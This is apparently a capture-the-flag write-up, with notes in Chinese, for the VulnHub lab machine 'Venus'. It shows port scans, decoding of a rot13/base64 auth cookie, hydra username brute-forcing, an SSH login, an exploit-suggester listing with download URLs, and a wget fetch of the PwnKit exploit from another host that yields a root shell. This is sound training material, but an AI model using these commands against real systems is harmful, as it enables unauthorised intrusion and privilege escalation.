---
date: 2025-01-26T19:03:28+08:00
title : 'VulnHub-Venus'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.1.42 -p 22,8080 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.5 (protocol 2.0)
| ssh-hostkey:
|   256 b0:3e:1c:68:4a:31:32:77:53:e3:10:89:d6:29:78:50 (ECDSA)
|_  256 fd:b4:20:d0:d8:da:02:67:a4:a5:48:f3:46:e2:b9:0f (ED25519)
8080/tcp open  http    WSGIServer 0.2 (Python 3.9.5)
|_http-title: Venus Monitoring Login
MAC Address: 08:00:27:18:54:5E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Linux 4.15 - 5.19 (97%), Linux 4.19 (97%), Linux 5.0 - 5.14 (97%), OpenWrt 21.02 (Linux 5.4) (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (95%), Linux 6.0 (94%), Linux 2.6.32 (91%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%)

$ nmap -sU --top-ports 25 192.168.1.42 -o nmapscan/nmap_udp
PORT      STATE         SERVICE
53/udp    open|filtered domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    filtered      tftp
111/udp   open|filtered rpcbind
123/udp   open|filtered ntp
135/udp   filtered      msrpc
137/udp   open|filtered netbios-ns
138/udp   filtered      netbios-dgm
139/udp   filtered      netbios-ssn
161/udp   open|filtered snmp
162/udp   filtered      snmptrap
445/udp   filtered      microsoft-ds
500/udp   open|filtered isakmp
514/udp   filtered      syslog
520/udp   open|filtered route
631/udp   filtered      ipp
998/udp   filtered      puparp
1434/udp  filtered      ms-sql-m
1701/udp  filtered      L2TP
1900/udp  open|filtered upnp
4500/udp  filtered      nat-t-ike
5353/udp  open|filtered zeroconf
49152/udp open|filtered unknown
49154/udp filtered      unknown
MAC Address: 08:00:27:18:54:5E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.1.42:8080 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,zip,html --random-agent
/admin                (Status: 301) [Size: 0] [--> /admin/]
```

进入 8080 可以看到一个凭证

我们使用 guest:guest 进行登陆

放到 burp 里面刷新一下查看包的内容

可以看到有 auth="Z3Vlc3Q6dGhyZmc= 的内容

```text
$ cred=$(echo 'Z3Vlc3Q6dGhyZmc=' | base64 -d ); echo $cred ; echo $cred > cred
guest:thrfg
```

看起来很像凯撒密码之类的东西，尝试 rot13 直接中了

csrftoken 只是去判断一下这个是不是用户自愿发出的请求，在服务器里面保存的session。

这里我们想到这个 auth 是这个人的身份信息，我们可以去劫持一下

然后我们想到之前的登录页面可以爆破去用户，因为它的用户名和密码是分开报错的

```text
$ hydra -L wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -p password 192.168.1.42 -s 8080 http-post-form "/:username=^USER^&password=^PASS^:Invalid username." -I
[8080][http-post-form] host: 192.168.1.42   login: guest   password: password
[8080][http-post-form] host: 192.168.1.42   login: magellan   password: password
[8080][http-post-form] host: 192.168.1.42   login: venus   password: password
```

之后仿照以上格式做了下面的变化

添加到 auth 里面

转发后再次刷新

再次获得一个 auth。

```text
$ cred=$(echo 'bWFnZWxsYW46aXJhaGZ2bmF0cmJ5YnRsMTk4OQ==' | base64 -d ); echo $cred ; echo $cred > cred2
magellan:irahfvnatrbybtl1989
```

irahfvnatrbybtl1989 尝试登录不行之后进行一遍 rot13

```text
zntryyna:venusiangeology1989
```

使用 venusiangeology1989 这个凭证

```text
$ ssh magellan@192.168.1.42
[magellan@venus ~]$ id
uid=1001(magellan) gid=1001(magellan) groups=1001(magellan) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023

[magellan@venus ~]$ ./les.sh

Available information:

Kernel version: 5.12.8
Architecture: x86_64
Distribution: fedora
Distribution version: 34
Additional checks (CONFIG_*, sysctl entries, custom Bash commands): performed
Package listing: from current OS

Searching among:

81 kernel space exploits
49 user space exploits

Possible Exploits:

[+] [CVE-2022-32250] nft_object UAF (NFT_MSG_NEWSET)

   Details: https://research.nccgroup.com/2022/09/01/settlers-of-netlink-exploiting-a-limited-uaf-in-nf_tables-cve-2022-32250/
https://blog.theori.io/research/CVE-2022-32250-linux-kernel-lpe-2022/
   Exposure: less probable
   Tags: ubuntu=(22.04){kernel:5.15.0-27-generic}
   Download URL: https://raw.githubusercontent.com/theori-io/CVE-2022-32250-exploit/main/exp.c
   Comments: kernel.unprivileged_userns_clone=1 required (to obtain CAP_NET_ADMIN)

[+] [CVE-2022-2586] nft_object UAF

   Details: https://www.openwall.com/lists/oss-security/2022/08/29/5
   Exposure: less probable
   Tags: ubuntu=(20.04){kernel:5.12.13}
   Download URL: https://www.openwall.com/lists/oss-security/2022/08/29/5/1
   Comments: kernel.unprivileged_userns_clone=1 required (to obtain CAP_NET_ADMIN)

[+] [CVE-2022-0847] DirtyPipe

   Details: https://dirtypipe.cm4all.com/
   Exposure: less probable
   Tags: ubuntu=(20.04|21.04),debian=11
   Download URL: https://haxx.in/files/dirtypipez.c

[+] [CVE-2021-4034] PwnKit

   Details: https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
   Exposure: less probable
   Tags: ubuntu=10|11|12|13|14|15|16|17|18|19|20|21,debian=7|8|9|10|11,fedora,manjaro
   Download URL: https://codeload.github.com/berdav/CVE-2021-4034/zip/main

[+] [CVE-2021-3156] sudo Baron Samedit

   Details: https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt
   Exposure: less probable
   Tags: mint=19,ubuntu=18|20, debian=10
   Download URL: https://codeload.github.com/blasty/CVE-2021-3156/zip/main

[+] [CVE-2021-3156] sudo Baron Samedit 2

   Details: https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt
   Exposure: less probable
   Tags: centos=6|7|8,ubuntu=14|16|17|18|19|20, debian=9|10
   Download URL: https://codeload.github.com/worawit/CVE-2021-3156/zip/main

[+] [CVE-2021-22555] Netfilter heap out-of-bounds write

   Details: https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html
   Exposure: less probable
   Tags: ubuntu=20.04{kernel:5.8.0-*}
   Download URL: https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c
   ext-url: https://raw.githubusercontent.com/bcoles/kernel-exploits/master/CVE-2021-22555/exploit.c
   Comments: ip_tables kernel module must be loaded

[+] [CVE-2017-0358] ntfs-3g-modprobe

   Details: https://bugs.chromium.org/p/project-zero/issues/detail?id=1072
   Exposure: less probable
   Tags: ubuntu=16.04{ntfs-3g:2015.3.14AR.1-1build1},debian=7.0{ntfs-3g:2012.1.15AR.5-2.1+deb7u2},debian=8.0{ntfs-3g:2014.2.15AR.2-1+deb8u2}
   Download URL: https://gitlab.com/exploit-database/exploitdb-bin-sploits/-/raw/main/bin-sploits/41356.zip
   Comments: Distros use own versioning scheme. Manual verification needed. Linux headers must be installed. System must have at least two CPU cores.

$ wget https://codeload.github.com/berdav/CVE-2021-4034/zip/main

[magellan@venus ~]$ wget http://192.168.1.32/vuln/main; unzip main; cd CVE-2021-4034-main

[magellan@venus CVE-2021-4034-main]$ make
cc -Wall --shared -fPIC -o pwnkit.so pwnkit.c
cc -Wall    cve-2021-4034.c   -o cve-2021-4034
echo "module UTF-8// PWNKIT// pwnkit 1" > gconv-modules
mkdir -p GCONV_PATH=.
cp -f /usr/bin/true GCONV_PATH=./pwnkit.so:.

[magellan@venus CVE-2021-4034-main]$ ./cve-2021-4034
sh-5.1# id
uid=0(root) gid=0(root) groups=0(root),1001(magellan) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023

sh-5.1# cat /home/magellan/user_flag.txt
[user_flag_e799a60032068b27b8ff212b57c200b0]

sh-5.1# cat /root/root_flag.txt
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
@@@@@@@@@@@@@@@@@@@/##////////@@@@@@@@@@@@@@@@@@@@
@@@@@@@@@@@@@@(((/(*(/((((((////////&@@@@@@@@@@@@@
@@@@@@@@@@@((#(#(###((##//(((/(/(((*((//@@@@@@@@@@
@@@@@@@@/#(((#((((((/(/,*/(((///////(/*/*/#@@@@@@@
@@@@@@*((####((///*//(///*(/*//((/(((//**/((&@@@@@
@@@@@/(/(((##/*((//(#(////(((((/(///(((((///(*@@@@
@@@@/(//((((#(((((*///*/(/(/(((/((////(/*/*(///@@@
@@@//**/(/(#(#(##((/(((((/(**//////////((//((*/#@@
@@@(//(/((((((#((((#*/((///((///((//////(/(/(*(/@@
@@@((//((((/((((#(/(/((/(/(((((#((((((/(/((/////@@
@@@(((/(((/##((#((/*///((/((/((##((/(/(/((((((/*@@
@@@(((/(##/#(((##((/((((((/(##(/##(#((/((((#((*%@@
@@@@(///(#(((((#(#(((((#(//((#((###((/(((((/(//@@@
@@@@@(/*/(##(/(###(((#((((/((####/((((///((((/@@@@
@@@@@@%//((((#############((((/((/(/(*/(((((@@@@@@
@@@@@@@@%#(((############(##((#((*//(/(*//@@@@@@@@
@@@@@@@@@@@/(#(####(###/((((((#(///((//(@@@@@@@@@@
@@@@@@@@@@@@@@@(((###((#(#(((/((///*@@@@@@@@@@@@@@
@@@@@@@@@@@@@@@@@@@@@@@%#(#%@@@@@@@@@@@@@@@@@@@@@@
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
Congratulations on completing Venus!!!
If you have any feedback please contact me at SirFlash@protonmail.com
[root_flag_83588a17919eba10e20aad15081346af]
```
